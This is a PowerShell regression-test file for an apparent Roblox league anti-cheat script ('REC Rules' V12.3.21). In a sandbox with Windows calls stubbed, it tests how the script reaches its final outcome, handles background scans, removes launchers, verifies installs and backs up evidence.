# Regression tests for the REC Rules script (V12.3.21).
# "executed" = the shipped function was loaded from the script and run (Windows calls are replaced by stubs).
# "static"   = the script text or parse tree was inspected; nothing was run.
# Usage: ./tests/Test-RecRules-Fixes.ps1 [-Script path]
# -Part 1/3 runs only the first third of the test groups (then 2/3 and 3/3), so the parts can run at the same time. Without it every test runs.
param([string]$Script = '', [string]$ResultPath = '', [string]$Part = '')
$ErrorActionPreference = 'Stop'
if (-not $Script) {
    # no path given: test the newest recrules_v*.ps1 in the folder above this one, so a version bump cannot leave this pointing at a file that is gone
    $found = @(Get-ChildItem -LiteralPath (Split-Path -Parent $PSScriptRoot) -Filter 'recrules_v*.ps1' -File -ErrorAction SilentlyContinue |
        Sort-Object -Descending { $v = $null; $n = ($_.BaseName -replace '^recrules_v', ''); if ($n -notmatch '\.') { $n += '.0' }; if ([version]::TryParse($n, [ref]$v)) { $v } else { [version]'0.0' } })
    if ($found.Count -eq 0) { throw 'No recrules_v*.ps1 was found in the folder above the tests folder. Pass it with -Script <path>.' }
    $Script = $found[0].FullName
}
$Script = (Resolve-Path -LiteralPath $Script).Path
# Windows PowerShell 5.1 does not load the ZIP classes by itself (PowerShell 7 does); the zip tests below use them directly
foreach ($asm in 'System.IO.Compression', 'System.IO.Compression.FileSystem') { try { Add-Type -AssemblyName $asm -ErrorAction Stop } catch {} }
$source = [System.IO.File]::ReadAllText($Script)
$tok = $null; $perr = $null
$ast = [System.Management.Automation.Language.Parser]::ParseFile($Script, [ref]$tok, [ref]$perr)
$funcAsts = @($ast.FindAll({ $args[0] -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true))
$libAst = $ast.Find({ $args[0] -is [System.Management.Automation.Language.AssignmentStatementAst] -and $args[0].Left.Extent.Text -eq '$global:ForensicLib' }, $true)
$libText = $libAst.Right.Expression.Value
$libParseErrors = $null
$libTree = [System.Management.Automation.Language.Parser]::ParseInput($libText, [ref]$null, [ref]$libParseErrors)

# load the shipped functions (top level of the script only)
$top = @($ast.EndBlock.Statements | Where-Object { $_ -is [System.Management.Automation.Language.FunctionDefinitionAst] })
foreach ($f in $top) { . ([scriptblock]::Create($f.Extent.Text)) }
foreach ($f in @($libTree.EndBlock.Statements | Where-Object { $_ -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $_.Name -in @('FRun', 'FTrusted', 'FInit', 'FUserFolders', 'FCloudOnly', 'FWaitForRobloxIdle', 'FRobloxIsOpen', 'FYieldToRoblox', 'FBudgetUsed', 'FPartial', 'FSha') })) { . ([scriptblock]::Create($f.Extent.Text)) }
foreach ($a in @($libTree.EndBlock.Statements | Where-Object { $_ -is [System.Management.Automation.Language.AssignmentStatementAst] -and $_.Left.Extent.Text -in '$global:FTrustedSignerRx', '$global:FUserRx', '$global:FWinDir', '$global:FWinOwned' })) { . ([scriptblock]::Create($a.Extent.Text)) }
# the script's own constant tables
function Import-Assignment([string]$left) {
    foreach ($a in @($ast.EndBlock.Statements | Where-Object { $_ -is [System.Management.Automation.Language.AssignmentStatementAst] -and $_.Left.Extent.Text -eq $left })) { . ([scriptblock]::Create($a.Extent.Text)) }
}
foreach ($n in '$global:FindingCatalog', '$global:StrongCats', '$global:InconclusiveCats', '$global:InconclusiveRx', '$global:RuleDefs', '$global:GapRx', '$global:States', '$global:RobloxSignerCn', '$global:ThirdPartyLaunchers', '$global:HeavyScanSteps', '$global:RobloxRunningCache', '$global:InstallWatch') { Import-Assignment $n }
foreach ($a in @($ast.EndBlock.Statements | Where-Object { $_.Extent.Text -match '^\$global:FindingCatalog\s*(\+=|=)' })) { }
$theme = @{ Accent = 'White'; Header = 'White' }

$script:Results = New-Object System.Collections.ArrayList
$partNo = 1; $partOf = 1; if ($Part) { if ($Part -notmatch '^(\d+)/(\d+)$' -or [int]$matches[1] -lt 1 -or [int]$matches[1] -gt [int]$matches[2]) { throw '-Part must look like 1/3' }; $partNo = [int]$matches[1]; $partOf = [int]$matches[2] }
$script:GroupPart = @{}
function T([string]$Kind, [string]$Group, [string]$Name, [scriptblock]$Body) {
    if ($partOf -gt 1) {
        # groups are handed out in the order they first appear; the tests of one group stay together, because some build on the one before
        if (-not $script:GroupPart.ContainsKey($Group)) { $script:GroupPart[$Group] = ($script:GroupPart.Count % $partOf) + 1 }
        if ($script:GroupPart[$Group] -ne $partNo) { return }
    }
    $ok = $false; $msg = ''; $clock = [System.Diagnostics.Stopwatch]::StartNew()
    try { Reset-State; $r = & $Body; $ok = ($r -is [bool] -and $r); if (-not $ok) { $msg = "returned: $r" } } catch { $msg = $_.Exception.Message }
    # a stand-in that a test put in place of a shipped function never reaches the next test, whatever the order
    foreach ($n in @($script:Shipped.Keys)) { if (-not [object]::ReferenceEquals((Get-Item "function:$n").ScriptBlock, $script:Shipped[$n])) { Set-Item "function:script:$n" $script:Shipped[$n]; $script:Shipped[$n] = (Get-Item "function:$n").ScriptBlock } }
    [void]$script:Results.Add([PSCustomObject]@{ Kind = $Kind; Group = $Group; Name = $Name; Passed = $ok; Message = $msg; Ms = [int]$clock.ElapsedMilliseconds })
}

$savedTemp = $env:TEMP
$sandbox = Join-Path ([System.IO.Path]::GetTempPath()) ('recfix_' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $sandbox | Out-Null
$savedLocal = $env:LOCALAPPDATA; $savedPf = $env:ProgramFiles; $savedPf86 = ${env:ProgramFiles(x86)}
# from here to the end in one 'try': when the tests are stopped with Ctrl+C the folders of this window are put back too
try {

# ---- Windows-facing calls are stubbed ----
function Write-Host {}
function Add-TL {}
function Add-Note($m) { [void]$global:TestNotes.Add($m) }
function Add-Custody($a, $d) { [void]$global:TestCustody.Add("$a :: $d") }
function Get-PhaseFor { 'BEFORE' }
function Stop-SessionGuard {}
function Show-DisplayAlertIfAny {}
function Open-ViewerTool {}
function Pause-ForCamera {}
function Section {}
function Start-Sleep {}
function Get-ReinstallRecoveryLines { @('recovery') }
function Read-Host { param($p) if ($global:Answers.Count -eq 0) { throw "unexpected prompt: $p" }; $v = $global:Answers.Dequeue(); if ($v -is [scriptblock]) { return (& $v) }; return $v }
function Get-FileSha($p) { (Get-FileHash -LiteralPath $p -Algorithm SHA256).Hash }
# ---- safety net: on a real Windows PC nothing in this file may download, start or close a program ----
# (on Linux these commands simply did not exist; on Windows an un-stubbed call would be real)
function Invoke-WebRequest { throw 'the tests never use the network (Invoke-WebRequest was reached without a stand-in)' }
function Invoke-RestMethod { throw 'the tests never use the network (Invoke-RestMethod was reached without a stand-in)' }
function Start-BitsTransfer { throw 'the tests never use the network (Start-BitsTransfer was reached without a stand-in)' }
function Start-Process {}
function Stop-Process {}
function Set-Clipboard {}
# the list of open changes belongs to a real run; the tests of that list load the shipped functions themselves, with a key of their own
function Save-Pending {}
function Clear-Pending {}
function Update-CloseUndo {}
function Invoke-DesktopOpen { $global:DesktopOpened += @([string]$args[0]); return $false }
# what is running on the tester's PC must not change a result: by default the tests see no running programs
function Get-Process {}
# the reports folder of every test is in the sandbox: the Desktop of the person who runs the tests is never used
function Get-AcFolder { $d = Join-Path $sandbox 'ac'; New-Item -ItemType Directory $d -Force | Out-Null; $d }
# the functions that some helpers below replace for the whole file; T puts them back after every test
$script:Shipped = @{}
foreach ($n in @('Assert-SingleDisplay', 'Test-SecurityRules', 'Get-SystemStateLines', 'Assert-SingleDesktop', 'Assert-TaskbarVisible', 'Assert-NoStoreRoblox', 'Invoke-InstallCheck', 'Show-InstallVerification', 'Register-InstallVerification', 'Get-AcFolder', 'Get-ReinstallExplanation', 'Confirm-TypedAction', 'Request-SystemChange', 'Remove-FolderSafely', 'Wait-RobloxInstalled', 'Test-DownloadedRobloxInstaller', 'Start-AutoRobloxInstall') + @($top | Where-Object { $_.Name -like 'Step-*' } | ForEach-Object { $_.Name })) { $script:Shipped[$n] = (Get-Item "function:$n").ScriptBlock }

function Reset-State {
    $global:TestNotes = New-Object System.Collections.ArrayList
    $global:TestCustody = New-Object System.Collections.ArrayList
    $global:Answers = New-Object System.Collections.Queue
    $global:Findings = New-Object System.Collections.ArrayList; $global:FindingKeys = @{}; $global:FindingSeq = 0; $global:FindingTimeOverride = $null
    $global:Flags = New-Object System.Collections.ArrayList; $global:Meta = @{}
    $global:Collectors = [ordered]@{}; $global:Health = New-Object System.Collections.ArrayList
    $global:ReportData = @{ Sources = @{} }
    $global:DeferredScanSteps = New-Object System.Collections.ArrayList
    $global:RecorderData = @{ RwConflicts = @() }; $global:AbortRun = $false; $global:StrapRemoved = $false; $global:AllowSystemChanges = $false
    $global:FullChecks = $true; $global:SessionStart = (Get-Date).AddMinutes(-10); $global:MatchStart = $null; $global:MatchEnd = $null
    $global:BgJobs = @(); $global:BgLedger = @{ Started = 0; Finished = 0; StoppedOnTimeout = 0; StoppedAtExit = 0; StillRunningAtExit = 0 }
    $global:ForensicCover = New-Object System.Collections.ArrayList
    $global:InvalidReasons = @(); $global:RunMustRestart = $false; $global:EvidenceZips = New-Object System.Collections.ArrayList; $global:SilentChecks = New-Object System.Collections.ArrayList; $global:FindingInfoCache = @{}
}
function New-Presence($confirmed = @(), $nameOnly = @(), $errors = @()) {
    [PSCustomObject]@{
        Confirmed = @($confirmed | ForEach-Object { [PSCustomObject]@{ Headline = "Prohibited launcher: $_"; Subject = "launcher|$($_.ToLower())" } })
        NameOnly = @($nameOnly | ForEach-Object { [PSCustomObject]@{ Headline = "Unverified: $_"; Subject = "launcher-name|$($_.ToLower())" } })
        Errors = @($errors); Summary = @(@($confirmed) + @($nameOnly))
    }
}
function Outcome { (Get-CurrentFinalOutcome).Outcome }

# ===================== final outcome =====================
T executed outcome 'clean state is Compliant' { (Outcome) -eq 'CLEAN' }
foreach ($n in 'Investigation', 'Scans (END-OF-MATCH)', 'Scan-Startup (END-OF-MATCH)', 'Scan-Integrity (END-OF-MATCH)', 'Scan-RobloxLogs (END-OF-MATCH)', 'Scan-RobloxModules (END-OF-MATCH)', 'Final outcome report', 'Some future check name') {
    T executed outcome "failed check '$n' cannot end Compliant" { Set-Collector $n 'Failed' 'boom'; (Outcome) -eq 'INCOMPLETE' }
}
T executed outcome 'a failed health row cannot end Compliant' { [void]$global:Health.Add([PSCustomObject]@{ Name = 'UDP endpoint listing'; Status = 'FAILED'; Note = 'x' }); (Outcome) -eq 'INCOMPLETE' }
T executed outcome 'a V12 source that COULD NOT RUN cannot end Compliant' { $global:ReportData.Sources['Correlation'] = 'COULD NOT RUN: boom'; (Outcome) -eq 'INCOMPLETE' }
T executed outcome 'free text that is merely unrecognised in a non-core V12 source is not treated as a crash' { $global:ReportData.Sources['Extra information'] = 'setting A is 1'; (Outcome) -eq 'CLEAN' }
T executed outcome 'a core V12 source with text that is not understood cannot end Compliant' { $global:ReportData.Sources['Nearby Sharing'] = 'setting A is 1'; (Outcome) -eq 'INCOMPLETE' }
T executed outcome 'a measured league-rule break is a confirmed violation' { Add-Finding 'RULE' 'Display' 'two displays' 'd'; $r = Get-CurrentFinalOutcome; $r.Outcome -eq 'RULE BROKEN' -and $r.RulesOnly }
T executed outcome 'rule wording does not claim cheating' { Add-Finding 'RULE' 'Display' 'two displays' 'd'; (@(Get-FinalOutcomeLines) -join ' ') -match 'not by itself evidence that the player cheated' }
T executed outcome 'a known-cheat hash match without a V12 flag is unresolved, not Compliant' { Add-Finding 'CHECK' 'Software' 'A file matches a staff-supplied known-cheat SHA-256 hash' 'x'; (Outcome) -eq 'SUSPICIOUS' }
T executed outcome 'a Defender threat is unresolved, not Compliant and not confirmed' { Add-Finding 'CHECK' 'Windows Defender' 'Windows Defender detected a threat (event 1116)' 'x'; (Outcome) -eq 'SUSPICIOUS' }
T executed outcome 'an uncatalogued low-priority observation does not decide the outcome' { Add-Finding 'CHECK' 'Set-up' 'Something that looks like a launcher was seen but is not verified (nothing was removed)' 'FooStrap'; (Outcome) -eq 'CLEAN' }
T executed outcome 'a finding that already has a flag is not counted twice' { Add-Finding 'CHECK' 'Software' 'A file matches a staff-supplied known-cheat SHA-256 hash' 'x'; $global:Meta['F-0001'] = 1; @(Get-PlainFindingFlags $global:Findings $global:Meta).Count -eq 0 }
T executed outcome 'Tier 1 outcome states its scope' { $global:FullChecks = $false; (@(Get-FinalOutcomeLines) -join ' ') -match 'Tier 1 does not run' }
T executed outcome 'outcome file is rewritten when a later step fails, with a banner on flags.txt' {
    $w = Join-Path $sandbox 'pkg1'; New-Item -ItemType Directory $w -Force | Out-Null
    Set-Content (Join-Path $w 'FINAL_OUTCOME.txt') @(Get-FinalOutcomeLines); Set-Content (Join-Path $w 'flags.txt') 'old'
    Set-Collector 'Package step: scan health' 'Failed' 'x'; Update-FinalOutcomeFiles $w
    ((Get-Content (Join-Path $w 'FINAL_OUTCOME.txt'))[0] -match 'INCOMPLETE') -and ((Get-Content (Join-Path $w 'flags.txt') -Raw) -match 'OUTCOME CHANGED') }

# ===================== background workers and postponed scans =====================
function New-FakeJob($items, [bool]$done = $true) {
    $bag = New-Object System.Collections.ArrayList; foreach ($i in @($items)) { [void]$bag.Add($i) }
    $ps = [PSCustomObject]@{}; $ps | Add-Member ScriptMethod EndInvoke { param($a) } ; $ps | Add-Member ScriptMethod Dispose {} ; $ps | Add-Member ScriptMethod BeginStop { param($a, $b) }
    $rs = [PSCustomObject]@{}; $rs | Add-Member ScriptMethod Close {}; $rs | Add-Member ScriptMethod Dispose {}
    [PSCustomObject]@{ Name = 'artifacts'; PS = $ps; RS = $rs; Async = [PSCustomObject]@{ IsCompleted = $done }; Bag = $bag; Next = 0; Done = $false }
}
T executed workers 'a background step that FAILED makes the investigation Incomplete' { $global:BgJobs = @(New-FakeJob @([PSCustomObject]@{ Kind = 'COVER'; Title = 'ScanDrivers: FAILED after 1.0 s - boom' })); Merge-ForensicResults; (Outcome) -eq 'INCOMPLETE' }
T executed workers 'a sampler sub-check failure is recorded' { $global:BgJobs = @(New-FakeJob @([PSCustomObject]@{ Kind = 'COVER'; Title = 'FScanImports failed: boom' })); Merge-ForensicResults; (Outcome) -eq 'INCOMPLETE' }
T executed workers 'a finished background step stays Compliant' { $global:BgJobs = @(New-FakeJob @([PSCustomObject]@{ Kind = 'COVER'; Title = 'ScanDrivers: finished in 1.0 s' })); Merge-ForensicResults; (Outcome) -eq 'CLEAN' }
T executed workers 'a background scan stopped on timeout cannot end Compliant' { function Stop-BackgroundJob {}; $global:BgJobs = @(New-FakeJob @() $false); Merge-ForensicResults -Wait -TimeoutSec 0; (Outcome) -eq 'INCOMPLETE' }
function New-Sync($stop = $false, $hard = $false) { [hashtable]::Synchronized(@{ Stop = $stop; Hard = $hard }) }
T executed workers 'a background check is held while Roblox is open and resumes when it closes' {
    $global:FCtx = @{ Sync = (New-Sync) }; $global:Polls = 0
    function FRobloxIsOpen { $global:Polls++; return ($global:Polls -lt 4) }; function FNote {}
    $r = FWaitForRobloxIdle; $r -and $global:Polls -eq 4 -and $global:FCtx.Sync.Held }
T executed workers 'the hold ends when the match ends even if Roblox stays open' { $global:FCtx = @{ Sync = (New-Sync $true) }; function FRobloxIsOpen { $true }; FWaitForRobloxIdle }
T executed workers 'a stopping script runs no further background checks' { $global:FCtx = @{ Sync = (New-Sync $false $true) }; function FRobloxIsOpen { $true }; -not (FWaitForRobloxIdle) }
T executed workers 'FRun does not start a file check while Roblox is open and the script is stopping' {
    $global:FCtx = @{ Sync = (New-Sync $false $true) }; $global:Ran = 0
    function FRobloxIsOpen { $true }; function FAdd {}; function FScanRobloxInstall { $global:Ran++ }
    FRun 'roblox'; $global:Ran -eq 0 }
T executed workers 'FRun runs the check when Roblox is closed' {
    $global:FCtx = @{ Sync = (New-Sync) }; $global:Ran = 0
    function FRobloxIsOpen { $false }; function FAdd {}; function FScanRobloxInstall { $global:Ran++ }
    FRun 'roblox'; $global:Ran -eq 1 }
T executed workers 'the live sampler is not held' {
    $global:FCtx = @{ Sync = (New-Sync) }; $global:Ran = 0
    function FRobloxIsOpen { $true }; function FAdd {}; function FRunSampler { $global:Ran++ }
    FRun 'sampler'; $global:Ran -eq 1 }
T executed deferred 'a postponed check that ran later no longer leaves the result Incomplete' {
    Set-Collector 'Scan-RobloxMemory (END-OF-MATCH)' 'Skipped' 'postponed: Roblox was open'
    Set-Collector 'Scan-RobloxMemory (postponed)' 'Completed' ''; Resolve-PostponedCollector 'Scan-RobloxMemory'; (Outcome) -eq 'CLEAN' }
T executed deferred 'a postponed check that FAILED later stays unresolved' {
    Set-Collector 'Scan-Tamper (END-OF-MATCH)' 'Skipped' 'postponed: Roblox was open'
    Set-Collector 'Scan-Tamper (postponed)' 'Failed' 'x'; Resolve-PostponedCollector 'Scan-Tamper'
    $global:Collectors['Scan-Tamper (END-OF-MATCH)'].State -eq 'Skipped' -and (Outcome) -eq 'INCOMPLETE' }
T executed deferred 'Invoke-DeferredScans end to end clears the postponed entry' {
    function Test-RobloxRunning { $false }; function Measure-Step($n, $b) { & $b; Set-Collector $n 'Completed' '' }; function Scan-Startup($l) {}
    Set-Collector 'Scan-Startup (END-OF-MATCH)' 'Skipped' 'postponed: Roblox was open'; [void]$global:DeferredScanSteps.Add('Scan-Startup')
    Invoke-DeferredScans; (Outcome) -eq 'CLEAN' }
T executed deferred 'skipping postponed checks stays Incomplete' {
    function Test-RobloxRunning { $true }
    Set-Collector 'Scan-Startup (END-OF-MATCH)' 'Skipped' 'postponed: Roblox was open'; [void]$global:DeferredScanSteps.Add('Scan-Startup'); foreach ($a in '', '', 'SKIP') { $global:Answers.Enqueue($a) }
    Invoke-DeferredScans; (Outcome) -eq 'INCOMPLETE' }

# ===================== launcher policy =====================
T executed launcher 'removal is verified only with no confirmed launcher and no read errors' { function Get-LauncherPresence { New-Presence }; (Test-LauncherRemoval).Verified }
T executed launcher 'a remaining confirmed launcher is not verified removed' { function Get-LauncherPresence { New-Presence 'Fishstrap' }; -not (Test-LauncherRemoval).Verified }
T executed launcher 'an incomplete re-check is not verified removed' { function Get-LauncherPresence { New-Presence @() @() 'process list unavailable' }; -not (Test-LauncherRemoval).Verified }
T executed launcher 'a re-check that throws is not verified removed' { function Get-LauncherPresence { throw 'x' }; -not (Test-LauncherRemoval).Verified }
T executed launcher 'an unverified name match does not block removal' { function Get-LauncherPresence { New-Presence @() 'FooStrap' }; (Test-LauncherRemoval).Verified }
T executed launcher 'read-only route aborts after three failed re-checks' {
    function Get-LauncherPresence { New-Presence 'Bloxstrap' }; 1..3 | ForEach-Object { $global:Answers.Enqueue('') }
    (Invoke-StrapManualRemoval @('Bloxstrap') @('x')) -eq 'abort' -and -not $global:StrapRemoved }
T executed launcher 'read-only route continues once removal is verified on a later attempt' {
    $global:P = 0; function Get-LauncherPresence { $global:P++; if ($global:P -lt 2) { New-Presence 'Bloxstrap' } else { New-Presence } }
    $global:Answers.Enqueue(''); $global:Answers.Enqueue('')
    (Invoke-StrapManualRemoval @('Bloxstrap') @('x')) -eq 'continue' -and $global:StrapRemoved }
# set-up step with everything around the launcher logic stubbed
function Use-SetupStubs {
    Set-Item function:script:Start-Process {}; Set-Item function:script:Assert-SingleDisplay {}; Set-Item function:script:Test-SecurityRules {}; Set-Item function:script:Get-SystemStateLines { @() }
    foreach ($n in 'Assert-SingleDesktop', 'Assert-TaskbarVisible', 'Step-CoreIsolation') { Set-Item "function:script:$n" {} }; Set-Item function:script:Assert-NoStoreRoblox { $true }
    $script:tier = '2'
}
T executed launcher 'set-up: an unknown launcher-like folder is not removed and does not stop the run' {
    Use-SetupStubs; function Get-LauncherPresence { New-Presence @() 'FooStrap' }; function Remove-RobloxStrap { throw 'must not delete' }; function Invoke-StrapManualRemoval { throw 'must not ask for removal' }
    Invoke-Prerequisites; -not $global:AbortRun }
T executed launcher 'set-up (staff setting): launcher still present after deletion stops the run' {
    Use-SetupStubs; $global:AllowSystemChanges = $true; function Get-LauncherPresence { New-Presence 'Fishstrap' }; function Remove-RobloxStrap { $true }; function Request-SystemChange { $true }
    $global:Answers.Enqueue('Y'); Invoke-Prerequisites; $global:AbortRun -and -not $global:StrapRemoved }
T executed launcher 'set-up (staff setting): verified removal continues and only the confirmed listed name is deleted' {
    Use-SetupStubs; $global:AllowSystemChanges = $true; $global:P = 0; $global:Deleted = @()
    function Get-LauncherPresence { $global:P++; if ($global:P -eq 1) { New-Presence 'Fishstrap' 'Voidstrap' } else { New-Presence @() 'Voidstrap' } }
    function Remove-RobloxStrap($n) { $global:Deleted = @($n); $true }; function Request-SystemChange { $true }
    $global:Answers.Enqueue('Y'); Invoke-Prerequisites
    -not $global:AbortRun -and $global:StrapRemoved -and ($global:Deleted -join ',') -eq 'Fishstrap' }
T executed launcher 'set-up: an incomplete launcher check is recorded and cannot end Compliant' {
    Use-SetupStubs; function Get-LauncherPresence { New-Presence @() @() 'process list unavailable' }; Invoke-Prerequisites; (Outcome) -eq 'INCOMPLETE' }

# ===================== install check and reinstall =====================
function New-Assessment($errors = @(), $capped = $false) {
    $player = 'C:\x\RobloxPlayerBeta.exe'
    [PSCustomObject]@{ Status = 'Supported'; Findings = @(); Facts = [PSCustomObject]@{ Roots = @('C:\x'); Errors = @($errors); FilesCapped = $capped
        VersionDirs = @([PSCustomObject]@{ Name = 'version-new'; HasPlayer = $true; PlayerPath = $player; Created = (Get-Date) })
        Files = @([PSCustomObject]@{ Path = $player; SigStatus = 'Valid'; SigCn = 'Roblox Corporation' }) } }
}
T executed install 'a complete, signed, new install verifies' { (Get-InstallVerification (New-Assessment) $global:SessionStart).Ok }
T executed install 'an install that was only partly read does not verify' { -not (Get-InstallVerification (New-Assessment 'parts could not be listed') $global:SessionStart).Ok }
T executed install 'an install check that hit the file limit does not verify' { -not (Get-InstallVerification (New-Assessment @() $true) $global:SessionStart).Ok }
T executed install 'a partial install check is recorded as a coverage gap' {
    function Get-RobloxInstallAssessment { New-Assessment @() $true }; [void](Invoke-InstallCheck 'end of match'); (Outcome) -eq 'INCOMPLETE' }
function Use-ReinstallSandbox([string[]]$old = @(), [string[]]$new = @('version-new')) {
    $env:LOCALAPPDATA = Join-Path $sandbox ([guid]::NewGuid().ToString('N'))
    # an install for the whole PC on the tester's own computer must not change a result
    $env:ProgramFiles = Join-Path $env:LOCALAPPDATA 'pf'; ${env:ProgramFiles(x86)} = Join-Path $env:LOCALAPPDATA 'pf86'
    $v = Join-Path $env:LOCALAPPDATA 'Roblox' | Join-Path -ChildPath 'Versions'; New-Item -ItemType Directory -Path $v -Force | Out-Null
    foreach ($n in $old) { New-Item -ItemType Directory -Path (Join-Path $v $n) | Out-Null }
    if ($old.Count) { [System.Threading.Thread]::Sleep(1100) }
    $global:SessionStart = Get-Date
    if ($old.Count) { [System.Threading.Thread]::Sleep(1100) } else { $global:SessionStart = (Get-Date).AddMinutes(-1) }
    foreach ($n in $new) { New-Item -ItemType Directory -Path (Join-Path $v $n) | Out-Null }
    return $v
}
# Linux does not keep a creation time, so folder times are supplied by a stub in the two-folder cases
function Use-DirTimes {
    function script:Get-ChildItem {
        [CmdletBinding()] param([string]$LiteralPath, [switch]$Directory, [switch]$Recurse, [switch]$File, [string]$Filter, [switch]$Force)
        $items = @(Microsoft.PowerShell.Management\Get-ChildItem @PSBoundParameters)
        foreach ($i in $items) { if ($i.Name -like 'version-*') { [PSCustomObject]@{ Name = $i.Name; FullName = $i.FullName; CreationTime = $(if ($i.Name -like '*old*') { $global:SessionStart.AddDays(-3) } else { $global:SessionStart.AddSeconds(30) }) } } else { $i } }
    }
}
function Use-ReinstallStubs {
    Set-Item function:script:Invoke-InstallCheck { New-Assessment }; Set-Item function:script:Show-InstallVerification {}; Set-Item function:script:Register-InstallVerification {}
    Set-Item function:script:Get-AcFolder { $d = Join-Path $sandbox 'ac'; New-Item -ItemType Directory $d -Force | Out-Null; $d }
}
$origInstallCheck = ${function:Invoke-InstallCheck}; $origShow = ${function:Show-InstallVerification}; $origReg = ${function:Register-InstallVerification}
# 'Remove-Item function:script:X' removes nothing on Windows (PowerShell 5.1 and 7.4), so the stand-in is removed by its plain name
function Remove-DirTimes { Microsoft.PowerShell.Management\Remove-Item 'function:Get-ChildItem' -ErrorAction SilentlyContinue }
T executed reinstall 'manual: success when only new folders exist' { Use-ReinstallStubs; [void](Use-ReinstallSandbox); Use-DirTimes; try { $global:Answers.Enqueue(''); (Invoke-RobloxManualReinstall) -eq $true } finally { Remove-DirTimes } }
T executed reinstall 'manual: an old version folder left beside a new one is NOT a clean reinstall' { Use-ReinstallStubs; [void](Use-ReinstallSandbox @() @('version-old', 'version-new')); Use-DirTimes; try { 1..8 | ForEach-Object { $global:Answers.Enqueue('') }; (Invoke-RobloxManualReinstall) -eq $false -and (@($global:Findings | ForEach-Object { $_.Title }) -join '|') -match 'was not fully removed' } finally { Remove-DirTimes } }
T executed reinstall 'manual: pressing Enter before the installer is finished only asks again' {
    Use-ReinstallStubs; $vf = Use-ReinstallSandbox @() @('version-old'); Use-DirTimes; function Remove-Old { [IO.Directory]::Delete((Join-Path $vf 'version-old')) }
    try { $global:Answers.Enqueue(''); $global:Answers.Enqueue({ Remove-Old; '' }); $global:Answers.Enqueue({ [void][IO.Directory]::CreateDirectory((Join-Path $vf 'version-new')); '' }); (Invoke-RobloxManualReinstall) -eq $true -and $global:Answers.Count -eq 0 } finally { Remove-DirTimes } }
T executed reinstall 'manual: stops before any instruction if the old install cannot be examined' {
    Use-ReinstallStubs; [void](Use-ReinstallSandbox); function Invoke-InstallCheck { throw 'cannot read' }; (Invoke-RobloxManualReinstall) -eq $false }
T executed reinstall 'backup fails if a saved copy cannot be fingerprinted' {
    [void](Use-ReinstallSandbox); $r = Join-Path $env:LOCALAPPDATA 'Roblox'; New-Item -ItemType Directory (Join-Path $r 'logs') | Out-Null; Set-Content (Join-Path $r 'logs/a.log') 'x'
    function Get-FileSha($p) { if ($p -like '*manifest.json') { 'A' * 64 } else { 'not readable' } }; -not (Save-RobloxEvidenceBeforeReinstall -DestinationRoot (Join-Path $sandbox 'b1') -Assessment (New-Assessment) -RobloxRoot $r).Ok }
T executed reinstall 'backup saves the flag files of every version folder (more than 10 used to block the reinstall for good)' {
    [void](Use-ReinstallSandbox); $r = Join-Path $env:LOCALAPPDATA 'Roblox'; 1..25 | ForEach-Object { New-Item -ItemType Directory (Join-Path $r "Versions/v$_/ClientSettings") -Force | Out-Null; Set-Content (Join-Path $r "Versions/v$_/ClientSettings/ClientAppSettings.json") "{$_}" }
    $s = Save-RobloxEvidenceBeforeReinstall -DestinationRoot (Join-Path $sandbox 'b2') -Assessment (New-Assessment) -RobloxRoot $r; $s.Ok -and @($s.Files).Count -eq 25 }
T executed reinstall 'saved copies get a new date, so the upload ZIP takes them; the old date is kept in the list' {
    [void](Use-ReinstallSandbox); $r = Join-Path $env:LOCALAPPDATA 'Roblox'; New-Item -ItemType Directory (Join-Path $r 'logs/sub') -Force | Out-Null
    foreach ($n in 'logs/a.log', 'logs/sub/b.log') { Set-Content (Join-Path $r $n) 'x'; (Get-Item (Join-Path $r $n)).LastWriteTime = (Get-Date).AddDays(-9) }
    $global:SessionStart = (Get-Date).AddMinutes(-1)
    $s = Save-RobloxEvidenceBeforeReinstall -DestinationRoot (Join-Path $sandbox 'b4') -Assessment (New-Assessment) -RobloxRoot $r
    $s.Ok -and @($s.Files).Count -eq 2 -and @($s.Files | Where-Object { (Get-Item $_.Copy).LastWriteTime -lt $global:SessionStart }).Count -eq 0 -and @($s.Files | Where-Object { ([datetime]$_.SourceModified) -gt (Get-Date).AddDays(-8) }).Count -eq 0 }
T executed reinstall 'a log that is too big keeps its start and its end; a big other file is listed, not dropped silently' {
    [void](Use-ReinstallSandbox); $r = Join-Path $env:LOCALAPPDATA 'Roblox'; New-Item -ItemType Directory (Join-Path $r 'logs') -Force | Out-Null
    $b = New-Object byte[] (10MB); $b[0] = 65; $b[$b.Length - 1] = 90; [IO.File]::WriteAllBytes((Join-Path $r 'logs/big.log'), $b); [IO.File]::WriteAllBytes((Join-Path $r 'logs/big.dmp'), $b)
    $s = Save-RobloxEvidenceBeforeReinstall -DestinationRoot (Join-Path $sandbox 'b5') -Assessment (New-Assessment) -RobloxRoot $r
    $c = [IO.File]::ReadAllBytes(@($s.Files)[0].Copy); $m = Get-Content (Join-Path $s.Path 'manifest.json') -Raw
    $s.Ok -and @($s.Files).Count -eq 1 -and $s.NotCopied -eq 1 -and $c[0] -eq 65 -and $c[$c.Length - 1] -eq 90 -and $c.Length -lt 5MB -and $m -match 'big\.dmp' }
T executed reinstall 'backup succeeds and fingerprints logs and flag files' {
    [void](Use-ReinstallSandbox); $r = Join-Path $env:LOCALAPPDATA 'Roblox'; New-Item -ItemType Directory (Join-Path $r 'logs') | Out-Null; Set-Content (Join-Path $r 'logs/a.log') 'x'
    New-Item -ItemType Directory (Join-Path $r 'Versions/version-new/ClientSettings') | Out-Null; Set-Content (Join-Path $r 'Versions/version-new/ClientSettings/ClientAppSettings.json') '{}'
    $s = Save-RobloxEvidenceBeforeReinstall -DestinationRoot (Join-Path $sandbox 'b3') -Assessment (New-Assessment) -RobloxRoot $r; $s.Ok -and @($s.Files).Count -eq 2 }
function Use-StaffStubs($waitResult) {
    Use-ReinstallStubs; $global:AllowSystemChanges = $true; $global:WaitResult = $waitResult
    Set-Item function:script:Get-ReinstallExplanation { @() }; Set-Item function:script:Confirm-TypedAction { $true }; Set-Item function:script:Request-SystemChange { $true }
    Set-Item function:script:Get-Process {}; Set-Item function:script:Remove-FolderSafely { [PSCustomObject]@{ Ok = $true; Why = '' } }
    Set-Item function:script:Wait-RobloxInstalled { [bool]$global:WaitResult }
    Set-Item function:script:Test-DownloadedRobloxInstaller { [PSCustomObject]@{ Found = $false; Ok = $false; Path = ''; Why = 'stub' } }
    Set-Item function:script:Start-Process { }
    Set-Item function:script:Start-Sleep { }
